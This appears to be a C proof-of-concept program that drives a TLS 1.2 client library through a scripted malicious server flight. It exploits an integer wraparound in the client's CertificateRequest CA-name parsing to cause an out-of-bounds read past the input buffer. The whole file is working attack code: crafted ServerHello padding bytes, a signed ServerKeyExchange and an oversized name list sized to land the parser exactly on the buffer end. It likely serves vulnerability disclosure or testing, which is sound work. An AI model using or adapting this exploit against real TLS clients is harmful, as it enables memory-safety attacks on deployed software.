/*
 * Mbed TLS 4.3.0, TLS 1.2 client, ssl_parse_certificate_request(): the loop that prints the
 * CA names of a CertificateRequest message (compiled in when MBEDTLS_DEBUG_C is defined,
 * which the default configuration does)
 *
 *     for (size_t i = 0, dni_len = 0; i < dn_len; i += 2 + dni_len) {
 *         unsigned char *p = dn + i + 2;
 *         dni_len = MBEDTLS_GET_UINT16_BE(dn + i, 0);
 *         if (dni_len > dn_len - i - 2 || mbedtls_asn1_get_tag(&p, p + dni_len, ...) != 0 ||
 *             mbedtls_x509_get_name(&p, p + asn1_len, &name) != 0) { ... }
 *
 * When the loop reaches the last byte of the list (i == dn_len - 1), dn_len - i - 2 wraps
 * around to SIZE_MAX, the length check passes for every dni_len, and the name is parsed from
 * one byte past the end of the list, with a window of up to 64 KB.  The bytes there are
 * whatever the input buffer holds after the message: with this flight they are the tail of
 * the previous, full-size ServerHello record.  The name is shaped so that the parser steps
 * exactly onto the end of the input buffer and reads one byte beyond it.
 *
 * This program is the client; the server side is the scripted flight below (ServerHello,
 * Certificate, ServerKeyExchange signed with certs/srv.key, CertificateRequest), delivered
 * through the send/recv callbacks.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "mbedtls/ssl.h"
#include "mbedtls/x509_crt.h"
#include "mbedtls/pk.h"
#include "mbedtls/md.h"
#include "mbedtls/debug.h"
#include "psa/crypto.h"
#include "mb_geometry.h"        /* written by build.sh: MB_IN_BUFFER_LEN of this build */

#define ALLOC_END       MB_IN_BUFFER_LEN
#define SH_RANDOM       0x06    /* first byte of the ServerHello random, then +1 per byte */
#define SUITE           0xC013  /* TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA */
#define RDN_SZ          11
static const unsigned char RDN[RDN_SZ] = {
    0x30, 0x09, 0x31, 0x07, 0x30, 0x05, 0x06, 0x01, 0x2B, 0x13, 0x00
};
static const unsigned char P256_G[65] = {
    0x04,
    0x6B, 0x17, 0xD1, 0xF2, 0xE1, 0x2C, 0x42, 0x47, 0xF8, 0xBC, 0xE6, 0xE5, 0x63, 0xA4, 0x40, 0xF2,
    0x77, 0x03, 0x7D, 0x81, 0x2D, 0xEB, 0x33, 0xA0, 0xF4, 0xA1, 0x39, 0x45, 0xD8, 0x98, 0xC2, 0x96,
    0x4F, 0xE3, 0x42, 0xE2, 0xFE, 0x1A, 0x7F, 0x9B, 0x8E, 0xE7, 0xEB, 0x4A, 0x7C, 0x0F, 0x9E, 0x16,
    0x2B, 0xCE, 0x33, 0x57, 0x6B, 0x31, 0x5E, 0xCE, 0xCB, 0xB6, 0x40, 0x68, 0x37, 0xBF, 0x51, 0xF5
};
#define PARAMS_LEN      69      /* curve_type, named curve, point length, point */

/* dn_len = 13 * 1245 + 1: 1245 complete 13-byte entries and one extra byte */
#define N_RDN           1245
#define DN_LEN          (13 * N_RDN + 1)
#define CR_BODY         (8 + DN_LEN)
#define CR_HSLEN        (4 + CR_BODY)

static unsigned char *flight[4];
static size_t flight_len[4];
static int flight_n = 0, flight_cur = 0;
static size_t flight_off = 0;
static mbedtls_pk_context srv_pk;
static unsigned char ch_random[32];
static int have_ch_random = 0;
static size_t msg_off;          /* ssl->in_msg - ssl->in_buf */
static int debug_level = 0;

static void build_ske_and_cr(void);

static void add_flight(unsigned char *rec, size_t rec_len)
{
    flight[flight_n] = rec;
    flight_len[flight_n] = rec_len;
    flight_n++;
}

static unsigned char *put_rec(const unsigned char *msg, size_t msg_len)
{
    unsigned char *r = malloc(5 + msg_len);
    r[0] = 22; r[1] = 3; r[2] = 3;
    r[3] = (unsigned char)(msg_len >> 8);
    r[4] = (unsigned char)(msg_len & 0xFF);
    memcpy(r + 5, msg, msg_len);
    return r;
}

/* One record per call, so that every record starts at the start of the input buffer. */
static int recv_cb(void *ctx, unsigned char *buf, size_t len)
{
    size_t avail, n;
    (void) ctx;
    if (flight_cur >= flight_n) {
        return MBEDTLS_ERR_SSL_WANT_READ;
    }
    avail = flight_len[flight_cur] - flight_off;
    if (avail == 0) {
        flight_cur++; flight_off = 0;
        if (flight_cur >= flight_n) {
            return MBEDTLS_ERR_SSL_WANT_READ;
        }
        avail = flight_len[flight_cur];
    }
    n = (len < avail) ? len : avail;
    memcpy(buf, flight[flight_cur] + flight_off, n);
    flight_off += n;
    return (int) n;
}

/* The first outgoing record is the ClientHello: take its random and finish the flight. */
static int send_cb(void *ctx, const unsigned char *buf, size_t len)
{
    (void) ctx;
    if (!have_ch_random && len > 43 && buf[0] == 22 && buf[5] == 1) {
        memcpy(ch_random, buf + 11, 32);
        have_ch_random = 1;
        build_ske_and_cr();
    }
    return (int) len;
}

static void dbg_cb(void *ctx, int level, const char *file, int line, const char *str)
{
    (void) ctx; (void) file; (void) line;
    if (level <= debug_level) {
        fprintf(stderr, "DBG%d: %s", level, str);
    }
}

/* ServerKeyExchange (ECDHE P-256, signed with the server key) and the CertificateRequest. */
static void build_ske_and_cr(void)
{
    unsigned char sha_in[64 + PARAMS_LEN], hash[32], sig[512];
    unsigned char *params = sha_in + 64;
    size_t sig_len = 0, k;
    unsigned char *m, *rec;
    int i;

    memcpy(sha_in, ch_random, 32);
    for (i = 0; i < 32; i++) {
        sha_in[32 + i] = (unsigned char) (SH_RANDOM + i);
    }
    params[0] = 3;                                  /* named curve */
    params[1] = 0x00; params[2] = 0x17;             /* secp256r1 */
    params[3] = 65;
    memcpy(params + 4, P256_G, 65);

    if (mbedtls_md(mbedtls_md_info_from_type(MBEDTLS_MD_SHA256),
                   sha_in, 64 + PARAMS_LEN, hash) != 0 ||
        mbedtls_pk_sign(&srv_pk, MBEDTLS_MD_SHA256, hash, 32,
                        sig, sizeof(sig), &sig_len) != 0) {
        printf("signing the ServerKeyExchange failed\n");
        exit(3);
    }

    m = calloc(1, 4 + PARAMS_LEN + 4 + sig_len);
    m[0] = 12;
    m[1] = (unsigned char) ((PARAMS_LEN + 4 + sig_len) >> 16);
    m[2] = (unsigned char) ((PARAMS_LEN + 4 + sig_len) >> 8);
    m[3] = (unsigned char) (PARAMS_LEN + 4 + sig_len);
    memcpy(m + 4, params, PARAMS_LEN);
    m[4 + PARAMS_LEN] = 4; m[5 + PARAMS_LEN] = 1;   /* sha256, rsa */
    m[6 + PARAMS_LEN] = (unsigned char) (sig_len >> 8);
    m[7 + PARAMS_LEN] = (unsigned char) sig_len;
    memcpy(m + 8 + PARAMS_LEN, sig, sig_len);
    rec = put_rec(m, 4 + PARAMS_LEN + 4 + sig_len);
    free(m);
    add_flight(rec, 5 + 4 + PARAMS_LEN + 4 + sig_len);

    /* CertificateRequest: rsa_sign, sha256+rsa, then the CA name list of DN_LEN bytes */
    m = calloc(1, CR_HSLEN);
    m[0] = 13;
    m[1] = (unsigned char) (CR_BODY >> 16);
    m[2] = (unsigned char) (CR_BODY >> 8);
    m[3] = (unsigned char) CR_BODY;
    m[4] = 1; m[5] = 1;                             /* certificate_types: rsa_sign */
    m[6] = 0; m[7] = 2; m[8] = 4; m[9] = 1;         /* signature_algorithms: sha256+rsa */
    m[10] = (unsigned char) (DN_LEN >> 8);
    m[11] = (unsigned char) DN_LEN;
    for (k = 0; k < N_RDN; k++) {
        m[12 + 13 * k] = 0; m[13 + 13 * k] = RDN_SZ;
        memcpy(m + 14 + 13 * k, RDN, RDN_SZ);
    }
    m[12 + DN_LEN - 1] = 0xFF;                      /* the extra byte: high byte of dni_len */
    rec = put_rec(m, CR_HSLEN);
    free(m);
    add_flight(rec, 5 + CR_HSLEN);
}

int main(int argc, char **argv)
{
    const char *cert_path = argc > 1 ? argv[1] : "certs/srv.der";
    const char *key_path = argc > 2 ? argv[2] : "certs/srv.key.der";
    unsigned char *cert_der, *key_der, *m, *rec, *ext;
    long cert_len, key_len;
    size_t e, yy, attr_len, sh_len;
    FILE *f;
    int ret, i;
    mbedtls_ssl_context ssl;
    mbedtls_ssl_config conf;

    if (argc > 3) {
        debug_level = atoi(argv[3]);
    }
    setvbuf(stdout, NULL, _IONBF, 0);     /* the report goes to stderr; keep the lines in order */

    f = fopen(cert_path, "rb");
    if (f == NULL) { perror(cert_path); return 2; }
    fseek(f, 0, SEEK_END); cert_len = ftell(f); fseek(f, 0, SEEK_SET);
    cert_der = malloc((size_t) cert_len);
    if (fread(cert_der, 1, (size_t) cert_len, f) != (size_t) cert_len) { return 2; }
    fclose(f);
    f = fopen(key_path, "rb");
    if (f == NULL) { perror(key_path); return 2; }
    fseek(f, 0, SEEK_END); key_len = ftell(f); fseek(f, 0, SEEK_SET);
    key_der = malloc((size_t) key_len);
    if (fread(key_der, 1, (size_t) key_len, f) != (size_t) key_len) { return 2; }
    fclose(f);

    if (psa_crypto_init() != PSA_SUCCESS) { printf("psa_crypto_init failed\n"); return 1; }
    mbedtls_pk_init(&srv_pk);
    if ((ret = mbedtls_pk_parse_key(&srv_pk, key_der, (size_t) key_len, NULL, 0)) != 0) {
        printf("mbedtls_pk_parse_key -0x%04X\n", -ret);
        return 1;
    }

    mbedtls_ssl_init(&ssl);
    mbedtls_ssl_config_init(&conf);
    mbedtls_ssl_config_defaults(&conf, MBEDTLS_SSL_IS_CLIENT,
                                MBEDTLS_SSL_TRANSPORT_STREAM,
                                MBEDTLS_SSL_PRESET_DEFAULT);
    /* Any authmode works: the name list is parsed before the handshake fails on a
       untrusted server certificate.  OPTIONAL keeps the run short. */
    mbedtls_ssl_conf_authmode(&conf, MBEDTLS_SSL_VERIFY_OPTIONAL);
    mbedtls_ssl_conf_dbg(&conf, dbg_cb, NULL);
    mbedtls_debug_set_threshold(debug_level);
    if ((ret = mbedtls_ssl_setup(&ssl, &conf)) != 0) {
        printf("mbedtls_ssl_setup -0x%04X\n", -ret);
        return 1;
    }
    msg_off = (size_t) (ssl.in_msg - ssl.in_buf);
    printf("input buffer: %u bytes, handshake data at offset %zu\n",
           (unsigned) ALLOC_END, msg_off);
    mbedtls_ssl_set_bio(&ssl, NULL, send_cb, recv_cb, NULL);

    /* Where the CertificateRequest ends inside the input buffer, and where the walk has to
       land: the list ends at msg_off + CR_HSLEN, the name is parsed from one byte later. */
    e = msg_off + CR_HSLEN;
    yy = ALLOC_END - (e + 20);
    attr_len = yy + 7;

    /* Flight 1: ServerHello filling a whole record (16384 bytes of payload), with the walk
       bytes at the offsets the CertificateRequest will not overwrite. */
    sh_len = 16380;                                 /* handshake message body length */
    m = calloc(1, 4 + sh_len);
    m[0] = 2;
    m[1] = (unsigned char) (sh_len >> 16);
    m[2] = (unsigned char) (sh_len >> 8);
    m[3] = (unsigned char) sh_len;
    m[4] = 3; m[5] = 3;
    for (i = 0; i < 32; i++) {
        m[6 + i] = (unsigned char) (SH_RANDOM + i);
    }
    m[38] = 0;                                      /* no session id */
    m[39] = (unsigned char) (SUITE >> 8); m[40] = (unsigned char) SUITE;
    m[41] = 0;                                      /* no compression */
    m[42] = (unsigned char) ((sh_len - 40) >> 8);  /* extensions: 4 + 16336 bytes */
    m[43] = (unsigned char) (sh_len - 40);
    ext = m + 48;                                   /* extension data starts here */
    m[44] = 0x99; m[45] = 0x99;                     /* unknown extension type: ignored */
    m[46] = (unsigned char) ((sh_len - 44) >> 8);
    m[47] = (unsigned char) (sh_len - 44);
    if (e + 20 - msg_off > 4 + sh_len) {
        printf("geometry error\n");
        return 2;
    }
    {
        /* offset of the list end inside the ServerHello payload */
        unsigned char *w = ext + (e - msg_off) - 48;
        w[0]  = 0xFF;                               /* low byte of dni_len */
        w[1]  = 0x30; w[2] = 0x82; w[3] = 0xFF; w[4] = 0xF8;    /* SEQUENCE */
        w[5]  = 0x31; w[6] = 0x82; w[7] = 0xFF; w[8] = 0xF0;    /* SET */
        w[9]  = 0x30; w[10] = 0x82;                            /* SEQUENCE (RDN) */
        w[11] = (unsigned char) (attr_len >> 8); w[12] = (unsigned char) attr_len;
        w[13] = 0x06; w[14] = 0x01; w[15] = 0x2B;              /* OID 1.3.0 */
        w[16] = 0x13; w[17] = 0x82;                            /* PrintableString */
        w[18] = (unsigned char) (yy >> 8); w[19] = (unsigned char) yy;
    }
    rec = put_rec(m, 4 + sh_len);
    free(m);
    add_flight(rec, 5 + 4 + sh_len);

    /* Flight 2: the server certificate */
    m = calloc(1, 10 + (size_t) cert_len);
    m[0] = 11;
    m[1] = (unsigned char) ((6 + cert_len) >> 16);
    m[2] = (unsigned char) ((6 + cert_len) >> 8);
    m[3] = (unsigned char) (6 + cert_len);
    m[4] = (unsigned char) ((3 + cert_len) >> 16);              /* certificate_list length */
    m[5] = (unsigned char) ((3 + cert_len) >> 8);
    m[6] = (unsigned char) (3 + cert_len);
    m[7] = 0; m[8] = (unsigned char) (cert_len >> 8); m[9] = (unsigned char) cert_len;
    memcpy(m + 10, cert_der, (size_t) cert_len);
    rec = put_rec(m, 10 + (size_t) cert_len);
    free(m);
    add_flight(rec, 5 + 10 + (size_t) cert_len);

    printf("CertificateRequest: %d bytes, CA name list %d bytes; the list ends at offset %zu, "
           "the name walk reads at offset %d\n",
           CR_HSLEN, DN_LEN, e, (int) ALLOC_END);

    while ((ret = mbedtls_ssl_handshake_step(&ssl)) == 0) {
        printf("handshake step ok\n");
    }
    printf("mbedtls_ssl_handshake_step returned -0x%04X\n", -ret);
    mbedtls_ssl_free(&ssl);
    mbedtls_ssl_config_free(&conf);
    mbedtls_pk_free(&srv_pk);
    return 0;
}
